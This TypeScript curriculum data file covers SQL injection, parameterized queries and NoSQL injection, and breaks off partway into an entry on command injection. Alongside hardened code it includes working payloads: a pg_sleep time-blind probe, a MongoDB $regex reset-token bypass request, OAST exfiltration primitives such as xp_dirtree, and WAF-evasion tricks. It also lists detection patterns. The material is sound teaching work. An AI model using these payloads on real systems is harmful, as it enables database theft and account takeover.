import type { Technique } from "@/types/curriculum";

export const stage1aTechniques: Technique[] = [
  {
    id: 1,
    slug: "01-sql-injection",
    stageId: 1,
    title: "SQL Injection (SQLi - Error, Boolean, Time-Blind, OAST)",
    type: "Offensive",
    difficulty: "Foundation",
    summary:
      "Exploiting unsanitized database query concatenation to alter query logic, bypass authentication, fingerprint schemas, and exfiltrate records directly or out-of-band.",
    mentalModel:
      "SQL injection happens when an application mixes the control plane (SQL syntax and keywords) with the data plane (untrusted user input) inside a single string sent to the database parser. Because the SQL engine cannot tell where developer-authored syntax ends and user data begins, metacharacters like quotes, comments, or operators break out of string or numeric literals and rewrite the query's abstract syntax tree.",
    standards: [
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP ASVS 5.0 V1.2.4 (Parameterized Database Queries)",
      "CWE-89 (SQL Injection)",
      "MITRE ATT&CK T1190 (Exploit Public-Facing Application)",
    ],
    subtopics: [
      {
        title: "In-Band Extraction (Error-Based & UNION)",
        explanation:
          "When query results or verbose database errors are reflected in the HTTP response, attackers use UNION SELECT statements (matching column count and compatible types) or forced type-conversion errors to dump table names and sensitive columns directly.",
        keyMechanism:
          "Match column count via ORDER BY probing or NULL padding, then align types to read metadata tables like information_schema.columns.",
      },
      {
        title: "Boolean-Based Blind Inference",
        explanation:
          "When an application hides raw database errors and rows but changes its response behavior (HTTP status, content length, or wording) based on whether a condition evaluates true or false, attackers extract data one bit or character at a time.",
        keyMechanism:
          "Inject conditional predicates such as AND ASCII(SUBSTRING((SELECT ...),1,1))>77 and perform binary search across the character space.",
      },
      {
        title: "Time-Based Blind Extraction",
        explanation:
          "When responses are identical regardless of query outcome (such as asynchronous logging or silent password resets), attackers force the database thread to sleep conditionally so response latency acts as a 1-bit oracle.",
        keyMechanism:
          "Use engine-specific delay primitives like pg_sleep(5), SLEEP(5), or WAITFOR DELAY '0:0:5' inside CASE WHEN predicates.",
      },
      {
        title: "Out-of-Band (OAST) Exfiltration",
        explanation:
          "For non-blocking queries or strict latency-capped endpoints, testers trigger database-initiated DNS or HTTP lookups to a tester-controlled OAST domain with query results embedded as subdomain labels. This only works when the database host has outbound DNS or HTTP egress.",
        keyMechanism:
          "Engine features that touch the network: SQL Server `xp_dirtree` with a UNC path, Oracle `UTL_HTTP` / `UTL_INADDR`, MySQL `LOAD_FILE()` with a UNC path on Windows, PostgreSQL `COPY ... TO PROGRAM` (superuser or `pg_execute_server_program` only).",
      },
      {
        title: "Authentication Bypass and Database Fingerprinting",
        explanation:
          "Login queries built by concatenation let a tautology or comment truncate the password predicate. Before deeper extraction, testers fingerprint the engine and version because syntax, comment styles, and delay functions differ between PostgreSQL, MySQL, SQL Server, Oracle, and SQLite.",
        keyMechanism:
          "Compare engine-specific behavior: `version()` (PostgreSQL/MySQL), `@@version` (SQL Server/MySQL), `banner FROM v$version` (Oracle), `sqlite_version()`; string concat `||` vs `+` vs `CONCAT()`; comments `--`, `#`, `/* */`.",
      },
      {
        title: "Stacked Queries and Privilege Escalation Paths",
        explanation:
          "Some drivers accept multiple statements per call (SQL Server, PostgreSQL simple query protocol, MySQL with `multipleStatements: true`). Stacked queries turn a read-only injection into writes, and a high-privilege DB role can reach OS command execution.",
        keyMechanism:
          "Append `; <statement>` only where the driver allows multi-statements; impact depends on the DB role, so least-privilege accounts and disabled multi-statement modes cap the blast radius.",
      },
    ],
    practicalExample: {
      title: "Detecting and Exploiting Blind SQLi vs. Parameterized Query Behavior",
      scenario:
        "An e-commerce API searches orders by invoice status using raw string interpolation, allowing boolean and time-blind extraction even when database errors are suppressed.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "orders-search.vulnerable.ts",
        code: `import type { Request, Response } from "express";
import { pool } from "./db";

export async function findOrders(req: Request, res: Response) {
  const status = String(req.query.status ?? "open");
  // Trust boundary failure: untrusted query string interpolated into SQL syntax
  const sql = \`SELECT id, total_cents FROM orders WHERE status = '\${status}' LIMIT 25\`;
  const result = await pool.query(sql);
  return res.json({ count: result.rowCount, items: result.rows });
}

// Attacker Boolean & Time-Blind probes against /api/orders?status=...:
// open' AND (SELECT CASE WHEN (SUBSTRING(current_user,1,1)='p') THEN pg_sleep(4) ELSE pg_sleep(0) END) IS NULL--`,
        annotation:
          "Interpolating req.query.status lets a single quote terminate the string literal and append arbitrary SQL predicates, including pg_sleep() timing oracles.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "orders-search.safe.ts",
        code: `import type { Request, Response } from "express";
import { pool } from "./db";

const ALLOWED_STATUS = new Set(["open", "paid", "refunded", "cancelled"]);

export async function findOrders(req: Request, res: Response) {
  const raw = req.query.status ?? "open";
  // Reject arrays (?status=a&status=b) and unknown values before touching the DB
  if (typeof raw !== "string" || !ALLOWED_STATUS.has(raw)) {
    return res.status(400).json({ error: "invalid status" });
  }
  try {
    // Value travels as a bind parameter ($1); SQL text is a constant
    const result = await pool.query(
      "SELECT id, total_cents FROM orders WHERE status = $1 AND tenant_id = $2 LIMIT 25",
      [raw, res.locals.tenantId],
    );
    return res.json({ count: result.rowCount, items: result.rows });
  } catch {
    // Generic error: no driver message, no SQL text reflected to the client
    return res.status(500).json({ error: "internal error" });
  }
}`,
        annotation:
          "The SQL text is a constant and `status` is sent as a protocol-level bind value, so quotes and `pg_sleep()` stay inert data. The enum allowlist rejects payloads early, the type check blocks parameter-pollution arrays, and the generic catch removes the error-based oracle.",
      },
      walkthrough: [
        "Submit a single-quote probe (' or '') and compare status codes, body sizes, and latency against a baseline valid input.",
        "Confirm injection control by sending semantically equivalent true and false boolean expressions (' AND 'a'='a vs ' AND 'a'='b) and observing differential output.",
        "If output is invariant, switch to a conditional time delay (pg_sleep / SLEEP) or an OAST DNS callback if outbound database egress is permitted.",
        "Verify remediation by confirming that injected SQL syntax is rejected with HTTP 400 by the allowlist, and that payloads which pass validation are bound as data with constant execution time.",
      ],
    },
    caveats: [
      {
        title: "Suppressed errors do not remove the oracle",
        detail:
          "Hiding stack traces only removes error-based extraction. Boolean differences in row counts or response size and timing differences still leak data. The only real fix is parameterization at every sink.",
      },
      {
        title: "Prepared statements do not protect SQL identifiers",
        detail:
          "Bind parameters ($1, ?) only represent scalar values. Interpolating column names in ORDER BY, table names, or ASC/DESC keywords still reintroduces SQL injection unless mapped through a strict server-side allowlist.",
      },
      {
        title: "Time-based probes distort under network jitter and connection pools",
        detail:
          "A single 5-second delay probe frequently causes false positives on noisy networks or locks a shared connection pool. Production testing must compare multiple samples against baseline p95 latency and minimize sleep durations.",
      },
      {
        title: "WAF signature rules are trivially bypassed",
        detail:
          "Relying on WAF regexes for UNION SELECT or SLEEP fails against inline SQL comments (/*!50000UNION*/), whitespace alternatives (%0a, /**/), scientific notation (1e0AND), and Unicode case folding.",
      },
    ],
    edgeCases: [
      {
        title: "Second-Order SQL Injection",
        scenario:
          "Registration safely inserts a username like admin'-- using a parameterized query, so no immediate exploit occurs. Later, a background export job or password-change query reads the stored username from the database and concatenates it directly into an unparameterized SQL statement.",
        mitigation:
          "Parameterize every database query across all internal batch jobs, triggers, and stored procedures, treating database-resident strings as untrusted input.",
      },
      {
        title: "ORDER BY and Dynamic Identifier Injection",
        scenario:
          "A table endpoint binds filter values with $1 but interpolates ?sort=created_at directly after ORDER BY. An attacker passes (CASE WHEN (SELECT current_setting('is_superuser'))='on' THEN id ELSE total_cents END) to leak secrets via row ordering.",
        mitigation:
          "Map incoming sort keys and directions through an explicit static lookup dictionary (e.g., Map<string, string>) and reject unknown keys with HTTP 400.",
      },
      {
        title: "Database Column Truncation & Multi-Byte Smuggling",
        scenario:
          "In older permissive SQL modes or legacy charsets (GBK/SJIS), an attacker submits a string padded to the column width ending with a backslash or multi-byte prefix, causing the database to truncate trailing characters or swallow the closing quote.",
        mitigation:
          "Enforce UTF-8 end-to-end, enable strict SQL modes (STRICT_ALL_TABLES), validate maximum lengths before persistence, and never concatenate stored values into SQL.",
      },
      {
        title: "Injection in Non-Obvious Inputs (Headers, Cookies, JSON Keys)",
        scenario:
          "Analytics middleware logs `User-Agent` or `X-Forwarded-For` into SQL by concatenation, or a JSON filter API builds `WHERE <key> = $1` from client-supplied object keys. Scanners that only fuzz query parameters miss these sinks.",
        mitigation:
          "Fuzz every input channel (headers, cookies, JSON keys, multipart field names) and enforce a SAST rule that flags any non-constant first argument to `query()`, `execute()`, or `raw()`.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy access logs",
        signal:
          "Requests with SQL metacharacters plus keywords in parameters (`'`, `--`, `/*`, `UNION SELECT`, `SLEEP(`, `pg_sleep`, `WAITFOR DELAY`, `xp_dirtree`) after URL decoding. Alert when one client sends more than 20 such requests in 5 minutes. False positives: names like O'Brien and free-text search boxes.",
      },
      {
        source: "Database logs (PostgreSQL log_min_error_statement, MySQL general/error log, SQL Server Extended Events)",
        signal:
          "Spikes in syntax errors (SQLSTATE 42601, MySQL 1064, SQL Server 102/105) from the application role, queries touching `information_schema` or `pg_catalog` from an OLTP role, or statement durations clustered at round values like 5s or 10s that point to sleep probes.",
      },
      {
        source: "APM / application error telemetry",
        signal:
          "Bursts of HTTP 500 responses on one endpoint correlated with driver exceptions (`unterminated quoted string`, `syntax error at or near`). Also response-size variance on a fixed endpoint from a single client, which suggests boolean inference.",
      },
      {
        source: "DNS resolver / egress firewall logs",
        signal:
          "Database servers issuing DNS lookups or SMB/HTTP connections to external domains (OAST exfiltration). DB hosts rarely need internet egress, so alert on any external lookup from the DB subnet.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Run a local lab with Docker (`docker run -p 8080:80 vulnerables/web-dvwa` or OWASP Juice Shop), plus PortSwigger Web Security Academy SQL Injection labs covering UNION extraction, blind boolean conditional responses, time delays, and OAST DNS lookups against PostgreSQL and MySQL targets.",
      tools: ["Burp Suite Community Edition", "sqlmap", "psql / sqlite3", "Nuclei", "DVWA / OWASP Juice Shop (Docker)"],
      verificationSteps: [
        "Demonstrate a differential boolean probe (true vs. false) that alters application behavior without triggering a 500 error.",
        "Fingerprint the database version and current database user in the lab using blind conditional timing or an OAST callback.",
        "Run `sqlmap -u 'http://localhost:8080/api/orders?status=open' --batch --level=3` before and after the fix; confirm it reports injectable before and no injectable parameters after.",
        "Confirm in proxy logs that the parameterized version returns HTTP 400 for non-allowlisted values and identical timing for all injection payloads.",
        "Confirm the WAF or DB log detection rule fires on the attack run and stays quiet during a normal functional test run.",
      ],
    },
    relatedIds: [2, 5, 30, 81],
  },
  {
    id: 2,
    slug: "02-parameterized-queries-safe-orm",
    stageId: 1,
    title: "Parameterized Queries & Safe ORM Binding",
    type: "Defensive",
    difficulty: "Foundation",
    summary:
      "Enforcing strict separation between compiled SQL command structure and untrusted data values using protocol-level bind parameters and safe ORM query builders.",
    mentalModel:
      "Parameterized queries eliminate SQL injection at the parser boundary: the application sends the query template with placeholders ($1, ?, :name) and the values in separate protocol fields. The database parses the template into a fixed syntax tree before any value is applied, so bound values are only ever literals, never SQL grammar. The control fails only where code builds SQL text from strings: raw escape hatches, identifiers, and dynamic SQL inside stored procedures.",
    standards: [
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP ASVS 5.0 V1.2.4 (Parameterized Database Queries)",
      "CWE-89 (SQL Injection)",
      "OWASP SQL Injection Prevention Cheat Sheet",
    ],
    subtopics: [
      {
        title: "Protocol-Level Prepared Statements",
        explanation:
          "Database wire protocols (such as PostgreSQL Extended Query Parse/Bind/Execute) parse the SQL AST independently from parameter payloads, guaranteeing that quotes, semicolons, and comments inside values cannot alter query semantics.",
        keyMechanism:
          "Prefer native binding: node-postgres `query(text, values)` uses the extended protocol; in mysql2 use `execute()` (server-side prepare) rather than `query()` (client-side escaping); in PHP PDO set `PDO::ATTR_EMULATE_PREPARES => false`.",
      },
      {
        title: "Safe ORM Patterns vs. Raw Escape Hatches",
        explanation:
          "Modern ORMs (Prisma, Drizzle, SQLAlchemy, Entity Framework) parameterize standard model methods by default, but every ORM exposes raw escape hatches ($queryRawUnsafe, text(), whereRaw) that reintroduce SQLi if misused.",
        keyMechanism:
          "Use tagged template helpers (`Prisma.sql`, Drizzle `sql` template, SQLAlchemy `text()` with `:name` binds) whenever writing custom SQL clauses; never pass an interpolated string to `$queryRawUnsafe`, `knex.raw`, or `whereRaw`.",
      },
      {
        title: "Identifier Allowlisting for Structural Clauses",
        explanation:
          "Because SQL syntax forbids bind parameters for table names, column names, ASC/DESC directions, or SQL keywords, dynamic sorting and filtering must resolve user strings against a static server-side map.",
        keyMechanism:
          "Translate user sort parameters via an immutable allowlist record and fall back to a safe default or return HTTP 400 on miss.",
      },
      {
        title: "Least-Privilege DB Roles & Read Isolation",
        explanation:
          "Even if a subtle logic bug occurs in a legacy query, restricting application database roles prevents stacked administrative commands, file reads, or cross-schema tampering.",
        keyMechanism:
          "Separate read-only analytics users from OLTP write roles and revoke access to dangerous built-ins (xp_cmdshell, COPY PROGRAM, pg_read_file).",
      },
    ],
    practicalExample: {
      title: "Hardening Dynamic Search and Sorting with Bind Parameters and Allowlist Maps",
      scenario:
        "An audit-log API filters by actor email, a list of event types, and a user-selected sort column and direction.",
      vulnerableOrAttack: {
        language: "typescript",
        filename: "audit-repo.vulnerable.ts",
        code: `import { prisma } from "./prisma";

export async function listAuditEvents(
  actor: string,
  sortCol: string,
  sortDir: string,
) {
  // Vulnerable: $queryRawUnsafe concatenates both value and identifier strings
  const query = \`
    SELECT id, action, created_at
    FROM audit_events
    WHERE actor_email = '\${actor}'
    ORDER BY \${sortCol} \${sortDir}
    LIMIT 50
  \`;
  return prisma.$queryRawUnsafe(query);
}`,
        annotation:
          "Using $queryRawUnsafe with template string interpolation exposes both the WHERE value and the ORDER BY clause to arbitrary SQL injection.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "audit-repo.safe.ts",
        code: `import { Prisma } from "@prisma/client";
import { prisma } from "./prisma";

const SORT_COLUMNS = new Map<string, Prisma.Sql>([
  ["created_at", Prisma.raw("created_at")],
  ["action", Prisma.raw("action")],
]);

const SORT_DIRS = new Map<string, Prisma.Sql>([
  ["asc", Prisma.raw("ASC")],
  ["desc", Prisma.raw("DESC")],
]);

export async function listAuditEvents(
  actor: string,
  sortCol: string,
  sortDir: string,
) {
  const safeCol = SORT_COLUMNS.get(sortCol) ?? Prisma.raw("created_at");
  const safeDir = SORT_DIRS.get(sortDir.toLowerCase()) ?? Prisma.raw("DESC");

  return prisma.$queryRaw\`
    SELECT id, action, created_at
    FROM audit_events
    WHERE actor_email = \${actor}
    ORDER BY \${safeCol} \${safeDir}
    LIMIT 50
  \`;
}`,
        annotation:
          "Prisma.$queryRaw tagged templates bind \${actor} as a wire parameter, while sortCol and sortDir only ever emit fixed static fragments from a Map lookup.",
      },
      walkthrough: [
        "Replace string-interpolated raw calls ($queryRawUnsafe / knex.raw concatenation) with tagged templates or explicit parameter arrays ($1, $2).",
        "Separate scalar values from structural SQL identifiers (column names, table names, sort directions).",
        "Resolve structural identifiers through an explicit server-side Map of pre-approved static SQL tokens, rejecting or defaulting unknown inputs.",
        "Enforce a SAST rule (e.g., Semgrep) in CI that blocks $queryRawUnsafe and non-literal SQL string construction.",
      ],
    },
    caveats: [
      {
        title: "Emulated prepares can still fail under exotic encodings",
        detail:
          "Drivers with client-side prepare emulation (such as legacy PHP PDO_MYSQL with ATTR_EMULATE_PREPARES=true) escape strings locally rather than using native binary protocol binding, creating risk if connection charsets mismatch.",
      },
      {
        title: "Stored procedures are not automatically safe",
        detail:
          "Calling a stored procedure with bound parameters only protects the outer call. If the procedure body builds dynamic SQL with EXEC(@sql) or EXECUTE IMMEDIATE without USING binds, SQL injection persists inside the database.",
      },
      {
        title: "LIKE wildcard amplification is not prevented by parameterization",
        detail:
          "Binding % or _ inside a parameterized LIKE $1 query prevents SQL syntax breakout but still allows expensive full-table wildcard scans (DoS) unless wildcard characters are escaped.",
      },
    ],
    edgeCases: [
      {
        title: "Dynamic IN (...) Array Length Binding",
        scenario:
          "Developers often fall back to `.join(',')` string concatenation when binding a variable-length array inside `WHERE id IN (...)`.",
        mitigation:
          "Use database-native array parameters (`WHERE id = ANY($1::uuid[])` in PostgreSQL) or generate exact placeholder slots (`?,?,?`) paired with an array of bound values.",
      },
      {
        title: "JSONB Path and Operator Injection",
        scenario:
          "PostgreSQL queries accepting a user-supplied JSON key for `payload->>'key'` cannot bind the operator syntax safely via string interpolation.",
        mitigation:
          "Use parameterized JSON extraction functions (`jsonb_extract_path_text(payload, $1)`) or validate the JSON key against a strict allowlist.",
      },
      {
        title: "Table-Partition Routing by Tenant or Date",
        scenario:
          "Analytics services dynamically select shard tables like `events_2026_11` from request parameters.",
        mitigation:
          "Compute table suffixes strictly from validated Date/Enum objects or look up the exact table identifier in an internal metadata catalog before executing.",
      },
      {
        title: "Dynamic SQL Inside Stored Procedures and Migrations",
        scenario:
          "The application binds `@name` correctly, but the T-SQL procedure runs `EXEC('SELECT * FROM users WHERE name = ''' + @name + '''')`. The outer call is safe while the inner dynamic SQL is injectable.",
        mitigation:
          "Inside procedures use `sp_executesql` with a parameter list (SQL Server), `EXECUTE ... USING` (PostgreSQL PL/pgSQL), or `EXECUTE IMMEDIATE ... USING` (Oracle). Use `quote_ident()` / `QUOTENAME()` for identifiers. Include procedure bodies in code review and SAST scope.",
      },
    ],
    detection: [
      {
        source: "CI pipeline logs (Semgrep / CodeQL)",
        signal:
          "New findings for non-literal SQL: `$queryRawUnsafe(`, `knex.raw(` with template interpolation, `cursor.execute(f\"...\")`, string `+` into `query()`. Alert on any new finding on the main branch and on rule suppressions (`nosemgrep`) added without a security reviewer.",
      },
      {
        source: "PostgreSQL statement logs (log_statement / log_min_duration_statement)",
        signal:
          "Sample logs for the application role: `execute <unnamed>: ... $1` lines with a `DETAIL: parameters:` entry indicate binding. `statement:` lines containing user-shaped literals (emails, search terms) indicate concatenation drift. Track the ratio per service and alert when it rises.",
      },
      {
        source: "WAF / DAST scan results (ZAP, Burp, Nuclei)",
        signal:
          "Scheduled scans reporting SQL syntax errors or timing differentials on endpoints marked as parameterized. Treat any positive as a control-failure incident. Common false positive: timing jitter on slow endpoints, so require two consistent samples.",
      },
      {
        source: "Database error logs",
        signal:
          "SQL syntax errors (SQLSTATE 42601 / MySQL 1064) from the application role. A parameterized code path should almost never produce syntax errors from user input, so any burst points to a raw query.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Refactor a vulnerable Express/PostgreSQL service (run locally with `docker compose` using the `postgres:17` image) with dynamic filtering, sorting, and IN-lists into parameterized queries, then verify zero findings with Semgrep and sqlmap.",
      tools: ["Semgrep", "pg / Prisma", "sqlmap", "PostgreSQL (Docker)"],
      verificationSteps: [
        "Before refactoring, run sqlmap against the sort and filter parameters and record the injectable findings as the baseline.",
        "Inspect PostgreSQL logs with log_statement='all' to confirm incoming payloads appear as bound parameters ($1) rather than inline SQL text.",
        "Run sqlmap against search and sort parameters with --level=5 --risk=3 and confirm zero injectable vectors.",
        "Send `?sort=created_at;DROP TABLE x` and `?sort=unknown` and confirm the allowlist falls back to the default column or returns HTTP 400.",
        "Confirm CI SAST rules fail the build if any raw SQL concatenation or $queryRawUnsafe call is introduced.",
      ],
    },
    relatedIds: [1, 3, 5, 81],
  },
  {
    id: 3,
    slug: "03-nosql-injection",
    stageId: 1,
    title: "NoSQL Injection",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Manipulating structured query operators, JSON object types, and server-side evaluation expressions in document databases like MongoDB to bypass authentication or exfiltrate secrets.",
    mentalModel:
      "NoSQL databases do not use SQL text strings, so developers often assume they are immune to injection. However, when a JSON body or query-string parser deserializes untrusted input into nested objects or arrays, query operators like $ne, $gt, or $regex slip directly into the database query AST and transform a literal equality check into a boolean or pattern-matching predicate.",
    standards: [
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP ASVS 5.0 V1.2.4 (Parameterized Database Queries, incl. NoSQL)",
      "CWE-943 (Improper Neutralization of Special Elements in Data Query Logic)",
      "MITRE ATT&CK T1190 (Exploit Public-Facing Application)",
    ],
    subtopics: [
      {
        title: "Query Operator Injection ($ne, $gt, $in)",
        explanation:
          "By sending a JSON object such as {\"$ne\": null} instead of a plain string, an attacker alters a findOne({ email, password }) lookup to match any record where the password field is not null.",
        keyMechanism:
          "Type confusion between scalar strings and operator dictionaries inside MongoDB/Mongoose filter objects.",
      },
      {
        title: "Query-String Nested Object Parsing (qs Abuse)",
        explanation:
          "Even GET endpoints without JSON bodies are vulnerable when frameworks like Express parse bracketed query keys (?token[$regex]=^a) into nested JavaScript objects.",
        keyMechanism:
          "Bracket notation in application/x-www-form-urlencoded or query strings produces structured operator objects automatically.",
      },
      {
        title: "Blind Extraction via $regex and Timing",
        explanation:
          "When authentication or lookup endpoints return different statuses or subtle errors on a match, attackers use $regex probes (^a, ^b, ...) to extract secret tokens, reset codes, or hidden fields character by character.",
        keyMechanism:
          "Anchor regular expressions (^prefix) with known-true user identifiers to perform linear or parallel character enumeration.",
      },
      {
        title: "Server-Side JavaScript Evaluation ($where / $function)",
        explanation:
          "Operators such as $where, mapReduce, or $function execute JavaScript inside the database engine, allowing boolean inference, ReDoS/CPU exhaustion, or code execution if unsanitized strings are concatenated.",
        keyMechanism:
          "Inject JavaScript expressions into $where strings (e.g., `' || sleep(5000) || '`) to trigger time-blind extraction. Server-side JavaScript is deprecated in MongoDB 8.0 and can be disabled with `security.javascriptEnabled: false`.",
      },
      {
        title: "Driver and ODM Defensive Primitives",
        explanation:
          "The safe pattern is to make every user value a literal. Validation enforces primitive types, `$eq` wrappers make comparisons literal, and ODM options strip or neutralize operator keys before the query reaches the server.",
        keyMechanism:
          "Mongoose 6+: `mongoose.set('sanitizeFilter', true)` wraps `$`-prefixed objects in `$eq`; `strictQuery: true` drops unknown paths. Raw driver: wrap values in `{ $eq: value }` and reject keys that start with `$` or contain `.`.",
      },
    ],
    practicalExample: {
      title: "Bypassing Password Reset Token Lookup via MongoDB Operator Injection",
      scenario:
        "A password reset verification endpoint looks up a user by email and resetToken directly from req.body without validating primitive string types.",
      vulnerableOrAttack: {
        language: "http",
        filename: "nosql-reset-bypass.http",
        code: `POST /api/auth/verify-reset HTTP/1.1
Host: app.example.internal
Content-Type: application/json

{
  "email": "admin@example.internal",
  "resetToken": { "$regex": "^9f3" }
}

# Vulnerable server code:
# const user = await users.findOne({ email: req.body.email, resetToken: req.body.resetToken });
# Token is stored in plaintext and compared by the database.
# HTTP 200 on prefix match vs 400 on miss gives a prefix oracle:
# a 64-char hex token falls in about 64 x 16 = 1,024 requests.`,
        annotation:
          "Sending an object with $regex instead of a string transforms an exact token equality check into a prefix oracle.",
      },
      hardenedOrDefense: {
        language: "typescript",
        filename: "verify-reset.safe.ts",
        code: `import crypto from "node:crypto";
import type { Request, Response } from "express";
import { z } from "zod";
import { usersCollection } from "./mongo";

const VerifyResetSchema = z.strictObject({
  email: z.email().max(254),
  resetToken: z.string().regex(/^[a-f0-9]{64}$/),
});

export async function verifyReset(req: Request, res: Response) {
  const parsed = VerifyResetSchema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid request payload" });
  }

  const { email, resetToken } = parsed.data;
  // $eq keeps the comparison literal even if validation is removed later
  const user = await usersCollection.findOne(
    { email: { $eq: email.toLowerCase() } },
    { projection: { resetTokenHash: 1, resetTokenExpiresAt: 1 } },
  );

  // Only a SHA-256 hash is stored; compare in constant time in the app, not in the DB
  const presented = crypto.createHash("sha256").update(resetToken).digest();
  const stored = Buffer.from(user?.resetTokenHash ?? "00".repeat(32), "hex");
  const match = stored.length === 32 && crypto.timingSafeEqual(presented, stored);
  if (!user || !match || user.resetTokenExpiresAt <= new Date()) {
    return res.status(401).json({ error: "Invalid or expired token" });
  }

  // Single use: burn the token immediately
  await usersCollection.updateOne(
    { _id: { $eq: user._id } },
    { $unset: { resetTokenHash: "", resetTokenExpiresAt: "" } },
  );
  return res.json({ verified: true });
}`,
        annotation:
          "A strict Zod schema rejects objects such as `{ \"$regex\": ... }` before database access, and `$eq` keeps the email lookup literal. The token is never used as a query predicate: the server stores only its SHA-256 hash and compares in constant time, so no prefix oracle exists. Expiry and single-use burn remove replay. Pair with per-account rate limiting.",
      },
      walkthrough: [
        "Test JSON and URL-encoded parameters by replacing scalar strings with {\"$ne\": \"\"} or query brackets param[$ne]=.",
        "Observe whether the database driver throws a cast error, accepts the operator object, or exposes differential responses.",
        "Where $regex is accepted, enumerate high-value secret fields (reset tokens, MFA backup codes, API keys) one character at a time.",
        "Validate defense by enforcing strict schema types (z.string()) and rejecting keys starting with $ or containing dots.",
      ],
    },
    caveats: [
      {
        title: "Express query parser defaults differ between Express 4 and 5",
        detail:
          "Express 4 defaults to the `qs` extended parser, which turns `?filter[role][$ne]=guest` into nested objects even when no JSON body exists. Express 5 switched the default to `simple` (`node:querystring`), which no longer builds nested objects but still returns arrays for repeated keys. Pin `app.set('query parser', 'simple')` explicitly and validate query schemas; JSON bodies remain injectable in both versions.",
      },
      {
        title: "Mongoose cast errors are only a partial accident, not a security boundary",
        detail:
          "Mongoose throws CastError on String schema fields when given an object, but Mixed fields, raw MongoDB driver calls, and dynamic aggregation pipelines ($match) remain directly injectable.",
      },
      {
        title: "Projection and $set mass-assignment intersect with NoSQL injection",
        detail:
          "Passing req.body directly into updateOne(..., { $set: req.body }) or projection objects lets attackers overwrite privileged fields or leak hashed passwords.",
      },
    ],
    edgeCases: [
      {
        title: "Regular Expression Denial of Service (ReDoS) via $regex",
        scenario:
          "An attacker submits {\"$regex\": \"^(a+)+$\"} against a large collection, locking database worker threads and degrading service availability.",
        mitigation:
          "Disable $regex on unvalidated user fields; if regex search is required, escape metacharacters or enforce strict query timeouts (maxTimeMS) and string-only validation.",
      },
      {
        title: "Blind Extraction via Aggregation $expr or $lookup",
        scenario:
          "Even when top-level $ keys are stripped, user-supplied JSON structures inside dynamic filter builders reach an aggregation $match or $project stage.",
        mitigation:
          "Never merge client JSON keys into filter ASTs; map approved filter fields explicitly from a strict DTO schema.",
      },
      {
        title: "Non-MongoDB Query DSL Injection (Elasticsearch / CouchDB)",
        scenario:
          "A search endpoint forwards user input into an Elasticsearch query_string or Painless script payload, allowing wildcard dumps or script execution.",
        mitigation:
          "Use parameterized match/term queries (never query_string on raw user text) and disable dynamic scripting where not needed.",
      },
    ],
    detection: [
      {
        source: "WAF / reverse proxy access logs",
        signal:
          "Query strings containing `[$` (for example `password[$ne]=`) or JSON bodies with keys starting with `$` (`$ne`, `$gt`, `$regex`, `$where`, `$expr`) on auth, reset, or search routes. Few legitimate clients send `$`-prefixed keys, so alert on the first occurrence per source IP.",
      },
      {
        source: "MongoDB profiler / slow query log (db.setProfilingLevel(1))",
        signal:
          "Queries on credential or token fields (`password`, `resetToken`, `apiKey`) whose filter shape contains `$regex`, `$ne`, or `$gt` instead of a plain equality, and any `$where` or `$function` execution from the application user. Also `maxTimeMS` expirations clustered on one collection (ReDoS).",
      },
      {
        source: "Application authentication logs",
        signal:
          "A single account receiving hundreds of reset-verification attempts with varying token values, or a login success with no prior failed attempts from a client that sent a non-string password field. Threshold example: more than 30 reset verifications per account per 10 minutes.",
      },
      {
        source: "APM / application error telemetry",
        signal:
          "Spikes of Mongoose `CastError` or Zod validation failures where the expected type was `string` and the received type was `object`. These indicate operator-injection probing. False positive: buggy clients sending nested objects after an API change.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Exploit operator injection and $regex token extraction in OWASP Juice Shop (`docker run -p 3000:3000 bkimminich/juice-shop`) or PortSwigger NoSQL Injection labs, then patch a local Express + MongoDB (`mongo:8` image) reset route with Zod, `$eq`, and hashed tokens.",
      tools: ["Burp Suite", "NoSQLMap", "MongoDB Compass / mongosh", "Zod"],
      verificationSteps: [
        "Bypass login or extract a hidden token field using $ne and $regex payloads over JSON and qs-encoded parameters.",
        "Verify that sending {\"$gt\": \"\"} after hardening returns HTTP 400 from schema validation without touching MongoDB (profiler shows no query).",
        "Re-run the $regex prefix script against the hardened route and confirm every request returns the same 400/401 status and body size.",
        "Confirm server-side $where scripting is disabled in mongod configuration (security.javascriptEnabled: false if unused) by running a `$where` query and observing the error.",
        "Confirm the WAF rule on `$`-prefixed keys fired during the attack run.",
      ],
    },
    relatedIds: [1, 2, 5, 19, 25],
  },
  {
    id: 4,
    slug: "04-command-ldap-xpath-injection",
    stageId: 1,
    title: "OS Command, LDAP & XPath Injection",
    type: "Offensive",
    difficulty: "Intermediate",
    summary:
      "Injecting shell metacharacters, CLI flags, directory filter syntax, or XML path predicates into backend OS, LDAP, or XPath interpreters to execute commands or bypass lookups.",
    mentalModel:
      "Every backend interpreter outside SQL - whether /bin/sh, an LDAP directory server, or an XPath engine - evaluates structured grammar from strings. When user input reaches a shell command line, a directory search filter, or an XPath predicate without boundary separation or canonical escaping, attacker syntax breaks out of the intended argument or literal value.",
    standards: [
      "OWASP Top 10:2025 A05 (Injection)",
      "OWASP ASVS 5.0 V1.2.5 (OS Command) / V1.2.6 (LDAP) / V1.2.7 (XPath)",
      "CWE-78 (OS Command Injection) / CWE-88 (Argument Injection)",
      "CWE-90 (LDAP Injection) / CWE-643 (XPath Injection)",
      "MITRE ATT&CK T1190 / T1059 (Command and Scripting Interpreter)",
    ],
    subtopics: [
      {
        title: "OS Command Injection & Shell Metacharacters",
        explanation:
          "Invoking /bin/sh or cmd.exe with concatenated strings lets attackers append commands using ;, &&, |, backticks, $(), newlines, or $IFS when spaces are filtered.",
        keyMechanism:
          "Eliminate shell invocation altogether via execve-style array APIs (execFile, subprocess.run(..., shell=False)).",
      },
      {
        title: "Argument Injection (Flag Abuse Without a Shell)",
        explanation:
